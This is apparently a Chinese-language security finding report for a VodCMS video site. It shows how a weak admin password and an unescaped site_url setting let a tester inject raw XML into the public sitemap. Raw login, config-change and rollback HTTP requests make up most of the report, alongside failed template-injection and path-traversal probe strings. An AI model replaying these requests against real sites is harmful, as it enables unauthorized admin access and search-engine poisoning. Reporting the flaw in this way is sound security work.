# VodCMS「映界影视」site_url → /sitemap.xml XML 节点注入

finding_id=803 / task#34，severity=low（SEO 投毒，非浏览器 XSS）

## 前置条件
- VodCMS :8088 明文 HTTP 公网可达（5 节点共用同一后端/管理员库，token 跨节点通用）
- 已持有超管 HS384 JWT：弱口令 admin（见 weak-password 条目 39640）
- `PUT /admin-api/v1/config/{site,seo}` 为"部分 JSON 合并写键"，无 CSRF/二次确认，改后每请求实时读 DB（2–3s 生效，无缓存）
- 出网环境若走系统代理，必须 `curl --noproxy '*'`，否则代理挑战页会造出假 200 / 假 JSON

## 复现步骤（原始请求）

### 1. 登录取 token
```http
POST /admin-api/v1/auth/login HTTP/1.1
Host: TARGET:8088
Content-Type: application/json

{"username":"admin","password":"<REDACTED：弱口令，见 weak-password 条目>"}
```
```http
HTTP/1.1 200 OK
{"code":0,"msg":"success","data":{"token":"eyJhbGciOiJIUzM4NCJ9..."}}
```

### 2. 注入 site_url
```http
PUT /admin-api/v1/config/site HTTP/1.1
Host: TARGET:8088
Authorization: Bearer <token>
Content-Type: application/json

{"site_url":"http://x-mkr18834\"><y-mkr18834>"}
```
```http
HTTP/1.1 200 OK
{"code":0,"msg":"success"}
```

### 3. 匿名读取 sitemap（无需鉴权）
```http
GET /sitemap.xml HTTP/1.1
Host: TARGET:8088
```
```http
HTTP/1.1 200 OK
Content-Type: application/xml;charset=UTF-8

<urlset ...><url><loc>http://x-mkr18834"><y-mkr18834>/</loc></url>...
```
5001 条 URL 全部携带该未转义值。

### 4. 回滚（必做）
```http
PUT /admin-api/v1/config/site HTTP/1.1
Host: TARGET:8088
Authorization: Bearer <token>
Content-Type: application/json

{"site_url":"http://localhost:8080"}
```

## 判据
- sitemap 中裸 `<y-mkr18834>` 计数 = 5001，实体化 `&lt;y-mkr18834&gt;` 计数 = 0 → 完全未做 XML 实体转义
- `Content-Type: application/xml;charset=UTF-8`，是 XML 上下文而非 HTML
- 同一 marker 在 `/`、`/vod/201438`、`/day` 均不出现 → 全站仅 sitemap 消费 site.site_url
- 回滚后 sitemap 恢复 285156B、marker 计数 0、config diff=NONE → 改动完全可控

## 常见失败原因
1. 走了系统代理 → 返回代理挑战页的假 200；加 `--noproxy '*'`
2. 目标不是 VodCMS（同机 :888/:8888 的 nginx 404、aaPanel 安全入口易误判）
3. 只测首页/SSTI 就下结论 —— 该键只在 `/sitemap.xml` 落地
4. 若 `<`、`"` 被转义为 `&lt;`、`&quot;` 则注入不成立（本目标实测为原样字符）

## 同产品相邻结论（阴性，别重复试）
- `site_name` / `seo.site_title` / `site.site_description`：`${7*7}`、`[[${7*7}]]`、`#{7*7}`、`%{7*7}`、`{{7*7}}`、`${'X'.getClass()}` 全部字面回显 → 无 SSTI
- HTML/属性上下文统一转义（`<`→`&lt;`、`"`→`&quot;`）→ 无存储型 output encoding validation
- `site.template_dir` 的 `../../` 与不存在模板名对渲染零影响，静态 `/theme/../` 被 nginx 400 → 无模板路径穿越
- 死键：`site_tj`、`seo.site_description` 当前模板无渲染点

## 影响
XML 节点注入 / SEO 投毒：可向 sitemap 注入任意 XML 结构并随全站 URL 放大，污染搜索引擎收录；不涉及脚本执行、命令执行或数据读写。